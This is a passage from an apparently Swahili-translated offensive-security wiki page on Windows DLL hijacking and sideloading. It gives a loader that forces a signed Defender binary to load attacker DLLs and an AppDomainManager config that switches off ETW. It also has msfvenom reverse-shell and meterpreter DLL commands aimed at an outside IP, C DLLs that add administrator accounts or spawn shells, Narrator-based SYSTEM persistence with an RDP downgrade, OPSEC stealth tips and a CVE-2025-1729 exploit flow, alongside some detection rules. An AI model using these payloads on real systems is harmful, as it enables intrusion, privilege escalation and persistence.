    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Mfano wa matumizi katika utekelezaji
- Weka xmllite.dll hasidi (inayotoa functions zinazohitajika au inayopitisha miito kwa ile halisi) kwenye saraka yako ya DllPath.
- Anzisha binary iliyosainiwa inayojulikana kutafuta xmllite.dll kwa jina kwa kutumia mbinu iliyoelezwa hapo juu. Loader hutambua import kupitia DllPath iliyotolewa na kupakia DLL yako kwa sideloading.

Mbinu hii imeonekana ikitumika katika mashambulizi halisi kuendesha misururu ya sideloading ya hatua nyingi: launcher ya awali huweka helper DLL, ambayo kisha huanzisha binary iliyosainiwa na Microsoft, inayoweza kutumiwa kwa hijacking, pamoja na DllPath maalum ili kulazimisha DLL ya mshambuliaji ipakuliwe kutoka saraka ya maandalizi.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>Hijacking ya .NET AppDomainManager kupitia `.exe.config`

Kwa shabaha za **.NET Framework**, sideloading inaweza kufanywa **kabla ya `Main()`** bila kurekebisha kumbukumbu kwa kutumia vibaya faili ya **`.exe.config`** iliyo karibu na programu. Badala ya kutegemea tu mpangilio wa utafutaji wa Win32 DLL, mshambuliaji huweka .NET EXE halali karibu na config hasidi na assembly moja au zaidi zinazodhibitiwa na mshambuliaji.

Jinsi msururu huo unavyofanya kazi:<sup>[[15]](#references)[[22]](#references)</sup>
1. EXE mwenyeji huanza na **CLR husoma `<exe>.config`**.
2. Config huweka **`<appDomainManagerAssembly>`** na **`<appDomainManagerType>`** ili runtime iunde instance ya `AppDomainManager` inayodhibitiwa na mshambuliaji.
3. Manager hasidi hupata **utekelezaji kabla ya `Main()`** ndani ya process ya mwenyeji inayoaminika.
4. Config hiyo hiyo inaweza kulazimisha CLR kutafuta assembly za ndani kwanza (kwa mfano `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) na inaweza kudhoofisha uthibitishaji/telemetry ya runtime bila kurekebisha msimbo moja kwa moja.

Muundo wa kampeni (mpangilio halisi wa vipengele vilivyopachikwa unaweza kutofautiana kulingana na directive / toleo la CLR):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Kwa nini hili linafaa:
- **`<probing privatePath="."/>`** hudumisha utatuzi wa assembly ndani ya saraka ya programu, na kuifanya folda hiyo kuwa eneo linalotabirika la kupakia msimbo kando.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** huhamishia utekelezaji kwenye msimbo wa mshambuliaji wakati wa uanzishaji wa CLR, kabla ya mantiki ya programu halali kuendeshwa.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** inaweza kuruhusu programu yenye uaminifu kamili kupakia assemblies zisizo na sahihi au zilizobadilishwa bila uthibitishaji wa strong name kushindwa.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** huepusha uelekezaji upya unaotokana na sera ya mchapishaji kwenda kwenye assemblies mpya zaidi.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** hufanya uteuzi wa runtime utabirike zaidi.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** inavutia hasa kwa sababu **CLR huzima mwonekano wake yenyewe kupitia ETW** kwa kutumia usanidi, badala ya implant kubadilisha `EtwEventWrite` kwenye kumbukumbu.

Mfuatano wa utendaji ulioonekana katika kampeni za hivi karibuni:
- Hatua ya 1 huweka `setup.exe`, `setup.exe.config`, na assemblies za ndani.
- Hatua ya 2 huzinakili kwenye folda inayoonekana halali ya **sasisho la AppData**, hubadilisha jina la programu inayoziendesha kuwa kitu kama `update.exe`, na kuizindua tena kupitia **task iliyoratibiwa**.
- Hatua ya 3 huthibitisha muktadha wa utekelezaji (kwa mfano, mchakato mzazi unaotarajiwa wa `svchost.exe` kutoka Task Scheduler) kabla ya kupakia DLL/export ya mwisho ya RAT.

Mawazo ya kutafuta dalili:
- **Programu tekelezi za .NET** zilizo na sahihi au zilizo halali kwa namna nyingine, zinazoendeshwa zikiwa na faili za **`.config`** zinazotia shaka karibu nazo katika maeneo ambayo watumiaji wanaweza kuandika.
- Faili za `.config` zilizo na **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`**, au **`etwEnable enabled="false"`**.
- Task zilizoratibiwa zinazozindua tena faili tekelezi za sasisho zilizopewa majina mapya kutoka **`%LOCALAPPDATA%`** au saraka za `\bin\update\` zinazohusiana na programu husika.
- Misururu ya michakato ya mzazi na mtoto ambapo task iliyoratibiwa huzindua programu inayoaminika ya .NET ambayo hupakia mara moja assemblies zisizo za mtengenezaji kutoka saraka yake yenyewe.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Isipokuwa katika mpangilio wa kutafuta DLL kulingana na nyaraka za Windows

Nyaraka za Windows zinataja baadhi ya isipokuwa katika mpangilio wa kawaida wa kutafuta DLL:

- Mfumo unapokutana na **DLL yenye jina sawa na DLL ambayo tayari imepakiwa kwenye kumbukumbu**, huruka utafutaji wa kawaida. Badala yake, hukagua uelekezaji upya na manifest kabla ya kutumia DLL ambayo tayari iko kwenye kumbukumbu. **Katika hali hii, mfumo hautafuti DLL**.
- Ikiwa DLL inatambuliwa kuwa **DLL inayojulikana** kwa toleo la sasa la Windows, mfumo hutumia toleo lake la DLL hiyo inayojulikana, pamoja na DLL zozote zinazotegemewa nayo, **bila kufanya utafutaji**. Ufunguo wa registry wa **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** una orodha ya DLL hizi zinazojulikana.
- Ikiwa **DLL ina vitegemezi**, utafutaji wa DLL hizo tegemezi hufanywa kana kwamba zimetajwa kwa **majina ya moduli** pekee, bila kujali kama DLL ya awali ilitambuliwa kwa kutumia njia kamili.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Kupandisha Haki za Ufikiaji

**Mahitaji**:

- Tambua mchakato unaoendeshwa au utakaoendeshwa kwa **haki tofauti za ufikiaji** (uhamaji wa mlalo), ambao **unakosa DLL**.
- Hakikisha kuna **ruhusa ya kuandika** katika **saraka** yoyote ambamo **DLL** **itatafutwa**. Eneo hili linaweza kuwa saraka ya programu tekelezi au saraka iliyo ndani ya njia ya mfumo.

Masharti haya ya awali si ya kawaida katika usanidi wa chaguo-msingi: programu tekelezi zenye haki za juu kwa kawaida hazina vitegemezi vya DLL vinavyokosekana, na watumiaji wa kawaida kwa kawaida hawawezi kuandika kwenye saraka zilizo katika njia za utafutaji za mfumo. Hata hivyo, mazingira yaliyosanidiwa vibaya yanaweza kuruhusu hali zote mbili.\
Ikiwa mahitaji yametimizwa, angalia mradi wa [UACME](https://github.com/hfiref0x/UACME). Ingawa lengo lake kuu ni kukwepa UAC, una PoC za DLL hijacking kwa matoleo mahususi ya Windows ambazo mara nyingi zinaweza kurekebishwa ili zitumie saraka uliyopata inayoruhusu kuandika.

Kumbuka kwamba unaweza **kukagua ruhusa zako katika folda** kwa kufanya hivi:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

Na **kagua ruhusa za folda zote ndani ya PATH**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Unaweza pia kukagua imports za executable na exports za dll kwa kutumia:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Kwa mwongozo kamili wa jinsi ya **kutumia vibaya DLL Hijacking ili kupandisha marupurupu** ukiwa na ruhusa za kuandika katika **folda ya System Path**, angalia:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Zana za kiotomatiki

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)itaangalia kama una ruhusa za kuandika katika folda yoyote iliyo ndani ya system PATH.\
Zana nyingine za kiotomatiki zinazofaa kugundua udhaifu huu ni **vitendakazi vya PowerSploit**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ na _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Mfano

Ukipata mazingira yanayoweza kutumiwa, mojawapo ya mambo muhimu zaidi ili kuyatumia kwa mafanikio ni **kuunda DLL inayotoa angalau vitendakazi vyote ambavyo faili tekelezi itaviingiza kutoka kwayo**. Hata hivyo, kumbuka kuwa DLL Hijacking inaweza kusaidia [kupandisha kutoka kiwango cha Medium Integrity hadi High **(kwa kukwepa UAC)**](../../authentication-credentials-uac-and-efs/index.html#uac) au kutoka[ **High Integrity hadi SYSTEM**](../index.html#from-high-integrity-to-system)**.** Unaweza kupata mfano wa **jinsi ya kuunda DLL halali** ndani ya uchunguzi huu wa DLL hijacking unaolenga DLL hijacking kwa ajili ya utekelezaji: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows)**.**\
Zaidi ya hayo, katika **sehemu inayofuata** unaweza kupata baadhi ya **misimbo ya msingi ya DLL** ambayo inaweza kuwa muhimu kama **violezo** au kwa kuunda **DLL inayotoa vitendakazi visivyohitajika**.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Kuunda na kukusanya DLL**

### **DLL Proxifying**

Kimsingi, **DLL proxy** ni DLL inayoweza **kutekeleza msimbo wako hasidi inapopakiwa**, lakini pia **kutoa vitendakazi** na **kufanya kazi** kama **inavyotarajiwa** kwa **kuelekeza miito yote kwenye maktaba halisi**.

Kwa kutumia zana [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) au [**Spartacus**](https://github.com/Accenture/Spartacus), unaweza **kubainisha faili tekelezi na kuchagua maktaba** unayotaka kuifanyia proxifying na **kuzalisha DLL ya proxified**, au **kubainisha DLL** na **kuzalisha DLL ya proxified**.

### **Meterpreter**

**Pata reverse shell (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Pata meterpreter (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Unda mtumiaji (x86 sikuona toleo la x64):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Yako mwenyewe

Katika hali nyingi, DLL unayoitengeneza lazima **i-export kila function inayoingizwa na mchakato lengwa**. Ikiwa export inayohitajika haipo, binary haiwezi kuitambua na exploit hushindwa.

<details>
<summary>Kiolezo cha DLL cha C (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Mfano wa DLL ya C++ unaohusisha uundaji wa mtumiaji</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>DLL mbadala ya C yenye sehemu ya kuingilia ya thread</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>DLL ya NativeAOT yenye uanzishaji unaochochewa na export

**Maktaba ya pamoja ya .NET NativeAOT** inayojitegemea inaweza kutumiwa kama DLL asilia iliyopandikizwa bila kutekeleza `DllMain` waziwazi. Fanya mbinu tuli za C# zipatikane kama export kwa kutumia `[UnmanagedCallersOnly(EntryPoint = "...")]`; programu mwenyeji asilia inapoiita mojawapo ya sehemu hizi za kuingilia zilizozalishwa na compiler, NativeAOT huanzisha moduli na mbinu ya `[ModuleInitializer]` huendeshwa kabla ya mwili wa mbinu ya C# iliyowekwa kama export. Faili inayotolewa haihitaji .NET runtime iliyosakinishwa kando.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

DLL bado inahitaji **majina ya export na saini zinazolingana na ABI** ambazo programu mwenyeji iliyochaguliwa huziita. Stubs za kiwango cha chini zinaweza kutosha kuchochea uanzishaji, lakini export zinazokosekana zinaweza kuzuia upakiaji, na saini isiyo sahihi inaweza kuharibu mwito. Orodhesha imports za programu mwenyeji na uhakiki matokeo kwa `dumpbin /exports payload.dll` kabla ya kubadilisha jina la faili iliyotolewa liwe jina la dependency linalotarajiwa na programu mwenyeji.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>DLL ya NativeAOT yenye export za kiwango cha chini</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Sanidi mradi kama maktaba shirikishi asilia ya Windows inayojitegemea:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Weka DLL iliyopewa jina jipya kando ya faili tekelezi iliyonakiliwa yenye udhaifu, kisha anzisha programu mwenyeji kupitia njia ya msimbo inayoita export inayolingana. Mbinu hii ya initializer huepusha kuweka kazi changamano moja kwa moja ndani ya `DllMain`, lakini masharti ya awali ya sideload hayajabadilika: loader lazima itambue dependency kwa jina, ichague saraka ya programu, na isiipate kwanza kupitia KnownDLLs, module ambayo tayari imepakiwa, uelekezaji upya wa SxS, au flags zenye vikwazo za `LOAD_LIBRARY_SEARCH_*`.<sup>[[26]](#references)[[30]](#references)</sup>

Kwa templates za kawaida za native, angalia [payloads za C za Windows](../windows-c-payloads.md). Hatua ya kwanza iliyopakiwa kwa sideload inaweza baadaye kutekeleza [process hollowing](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe), lakini hiyo ni mbinu tofauti ya injection, si sehemu ya mchakato wa kutambua DLL.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Utambuzi: upakiaji wa maktaba kwa kujifanya DLL nyingine

Elastic Defend 9.5.0 huongezea tukio la upakiaji wa maktaba `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` wakati faili iliyopakiwa haijasainiwa na Microsoft na jina lake la faili linalingana na orodha ya majina ya DLL za Windows/mfumo iliyohifadhiwa kwenye cache ya Elastic. Hii huhamishia uchanganuzi wa orodha ya majina ya faili, mahali pa mfumo, na saini kwenye sensor ya endpoint; kwa hiyo, EQL ya msingi inaweza kupunguzwa kuwa:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Ichukulie taarifa hii ya ziada kama kidokezo chenye thamani kubwa cha kufuatilia, si uthibitisho wa kujitosheleza. Ongeza kiwango cha uhakika wakati programu mwenyeji iliyotiwa sahihi inapopakia DLL kutoka kwenye saraka yake **inayoweza kuandikwa na mtumiaji**, DLL hiyo haina sahihi au haiaminiki, na `dll.Ext.relative_file_creation_time` inaonyesha kuwa iliundwa muda mfupi kabla ya kupakiwa. Weka mipaka ya vigezo vya kutenga kwenye mchapishaji mahususi + mchakato wa programu mwenyeji + njia ya usakinishaji; usipuuze jina la DLL linalogongana katika mfumo mzima, kwa sababu visakinishi na programu halali zinaweza kusambaza maktaba zao binafsi zenye majina yanayofanana na ya mfumo.<sup>[[26]](#references)</sup>

Kwenye sensa zisizo na taarifa hiyo ya ziada, kadiria tabia hii kwa kuhusianisha jina la DLL linalogongana na njia ya upakiaji isiyo ya mfumo, kukosekana kwa sahihi ya Microsoft au kuwepo kwa sahihi isiyoaminika, na kipindi kifupi kati ya kuundwa kwa faili na kupakiwa kwake. Hili linahitaji orodha ya majina ya DLL inayodumishwa na vigezo finyu vya kutenga kwa `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS`, na njia nyingine za usambazaji zilizoidhinishwa.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Uchunguzi wa Kesi: DLL Hijack ya Ujanibishaji wa Narrator OneCore TTS (Ufikivu/ATs)

Windows Narrator.exe bado hutafuta DLL ya ujanibishaji inayotegemea lugha, katika eneo linalotabirika inapowashwa, na DLL hiyo inaweza kutumiwa kutekeleza msimbo wowote na kudumisha ufikiaji.<sup>[[7]](#references)</sup>

Mambo muhimu
- Njia inayotafutwa (matoleo ya sasa): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Njia ya zamani (matoleo ya zamani zaidi): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Ikiwa DLL inayoweza kuandikwa na inayodhibitiwa na mshambuliaji ipo kwenye njia ya OneCore, hupakiwa na `DllMain(DLL_PROCESS_ATTACH)` hutekelezwa. Hakuna exports zinazohitajika.

Ugunduzi kwa kutumia Procmon
- Kichujio: `Process Name is Narrator.exe` na `Operation is Load Image` au `CreateFile`.
- Washa Narrator na uangalie jaribio la kupakia faili kutoka kwenye njia iliyo hapo juu.

DLL ya kiwango cha chini kabisa
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

Ukimya wa OPSEC
- Utekaji wa DLL wa kawaida utatoa sauti au kuonyesha ishara kwenye UI. Ili kubaki bila kujulikana, wakati wa kuambatisha, orodhesha threads za Narrator, fungua thread kuu (`OpenThread(THREAD_SUSPEND_RESUME)`) na uisimamishe kwa `SuspendThread`; kisha endelea kwenye thread yako mwenyewe. Tazama PoC kwa msimbo kamili.<sup>[[8]](#references)</sup>

Kuanzisha na kudumisha utekelezaji kupitia usanidi wa Accessibility
- Muktadha wa mtumiaji (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Kwa usanidi ulio hapo juu, kuanzisha Narrator hupakia DLL iliyowekwa. Kwenye desktop salama (skrini ya kuingia), bonyeza CTRL+WIN+ENTER ili kuanzisha Narrator; DLL yako hutekelezwa kama SYSTEM kwenye desktop salama.

Utekelezaji kama SYSTEM unaoanzishwa kupitia RDP (mwendo wa pembeni)
- Ruhusu tabaka la kawaida la usalama la RDP: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Unganisha kwenye host kupitia RDP; kwenye skrini ya kuingia, bonyeza CTRL+WIN+ENTER ili kuanzisha Narrator; DLL yako hutekelezwa kama SYSTEM kwenye desktop salama.
- Utekelezaji husimama kipindi cha RDP kinapofungwa—fanya injection au migration haraka.

Leta Accessibility Yako Mwenyewe (BYOA)
- Unaweza kunakili entry ya registry ya Accessibility Tool (AT) iliyojengewa ndani (kwa mfano, CursorIndicator), kuihariri ielekeze kwenye binary/DLL yoyote, kuiingiza, kisha kuweka `configuration` kuwa jina la AT hiyo. Hii huwezesha utekelezaji wa msimbo wowote kupitia mfumo wa Accessibility.

Maelezo
- Kuandika chini ya `%windir%\System32` na kubadilisha thamani za HKLM kunahitaji haki za admin.
- Mantiki yote ya payload inaweza kuwa ndani ya `DLL_PROCESS_ATTACH`; exports hazihitajiki.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Uchunguzi wa Kisa: CVE-2025-1729 - Kupandisha Haki kwa Kutumia TPQMAssistant.exe

Kisa hiki kinaonyesha **Phantom DLL Hijacking** katika TrackPoint Quick Menu ya Lenovo (`TPQMAssistant.exe`), kinachofuatiliwa kama **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Maelezo ya Udhaifu

- **Sehemu**: `TPQMAssistant.exe` iliyoko `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Task Iliyopangiwa Ratiba**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` huendeshwa kila siku saa 9:30 asubuhi katika muktadha wa mtumiaji aliyeingia.
- **Ruhusa za Saraka**: `CREATOR OWNER` inaweza kuandika humo, hivyo kuruhusu watumiaji wa ndani kuweka faili zozote.
- **Tabia ya Utafutaji wa DLL**: Hujaribu kupakia `hostfxr.dll` kutoka kwenye saraka yake ya kazi kwanza na hurekodi "NAME NOT FOUND" ikiwa haipo, jambo linaloonyesha kuwa utafutaji kwenye saraka ya ndani unapewa kipaumbele.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Utekelezaji wa Exploit

Mshambuliaji anaweza kuweka stub hasidi ya `hostfxr.dll` katika saraka hiyo hiyo, akitumia DLL inayokosekana kupata utekelezaji wa msimbo katika muktadha wa mtumiaji:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Mtiririko wa Shambulio

1. Ukiwa mtumiaji wa kawaida, weka `hostfxr.dll` kwenye `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Subiri kazi iliyoratibiwa iendeshwe saa 9:30 asubuhi katika muktadha wa mtumiaji wa sasa.
3. Ikiwa msimamizi ameingia wakati kazi hiyo inaendeshwa, DLL hasidi itaendeshwa katika kipindi cha msimamizi chenye kiwango cha kati cha uadilifu.
4. Unganisha mbinu za kawaida za kukwepa UAC ili kupandisha haki kutoka kiwango cha kati cha uadilifu hadi marupurupu ya SYSTEM.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Uchunguzi wa Kisa: Dropper ya MSI CustomAction + Kupakia DLL Kando kupitia Programu Mwenyeji Iliyotiwa Sahihi (wsc_proxy.exe)

Washambuliaji mara nyingi huunganisha droppers zinazotumia MSI na upakiaji wa DLL kando ili kuendesha payloads ndani ya mchakato unaoaminika na uliotiwa sahihi.<sup>[[10]](#references)</sup>

Muhtasari wa mfuatano
- Mtumiaji anapakua MSI. CustomAction inaendeshwa kimyakimya wakati wa usakinishaji kupitia GUI (kwa mfano, LaunchApplication au kitendo cha VBScript), na kuunda upya hatua inayofuata kutoka rasilimali zilizopachikwa.
- Dropper inaandika EXE halali iliyotiwa sahihi na DLL hasidi kwenye saraka ileile (mfano wa jozi: wsc_proxy.exe iliyotiwa sahihi na Avast + wsc.dll inayodhibitiwa na mshambuliaji).
- EXE iliyotiwa sahihi inapoanzishwa, mpangilio wa Windows wa kutafuta DLL hupakia wsc.dll kutoka saraka ya kazi kwanza, na kuendesha msimbo wa mshambuliaji ndani ya mchakato mzazi uliotiwa sahihi (ATT&CK T1574.001).

Uchambuzi wa MSI (mambo ya kutafuta)
- Jedwali la CustomAction:
  - Tafuta vipengee vinavyoendesha faili tekelezi au VBScript. Mfano wa muundo unaotia shaka: LaunchApplication inayoendesha faili iliyopachikwa bila kuonekana.
  - Katika Orca (Microsoft Orca.exe), chunguza majedwali ya CustomAction, InstallExecuteSequence na Binary.
- Payloads zilizopachikwa/zilizogawanywa katika MSI CAB:
  - Utoaji wa kiutawala: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Au tumia lessmsi: lessmsi x package.msi C:\out
  - Tafuta vipande vingi vidogo vinavyounganishwa na kusimbuliwa na VBScript CustomAction. Mtiririko wa kawaida:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Sideloading ya vitendo kwa kutumia wsc_proxy.exe
- Weka faili hizi mbili kwenye folda moja:
  - wsc_proxy.exe: programu halali iliyotiwa saini (Avast). Mchakato huu hujaribu kupakia wsc.dll kwa jina kutoka kwenye saraka yake.
  - wsc.dll: DLL ya mshambuliaji. Ikiwa exports maalum hazihitajiki, DllMain inaweza kutosha; vinginevyo, unda proxy DLL na uelekeze exports zinazohitajika kwenye maktaba halisi huku ukiendesha payload ndani ya DllMain.
- Unda payload ndogo ya DLL:

```c
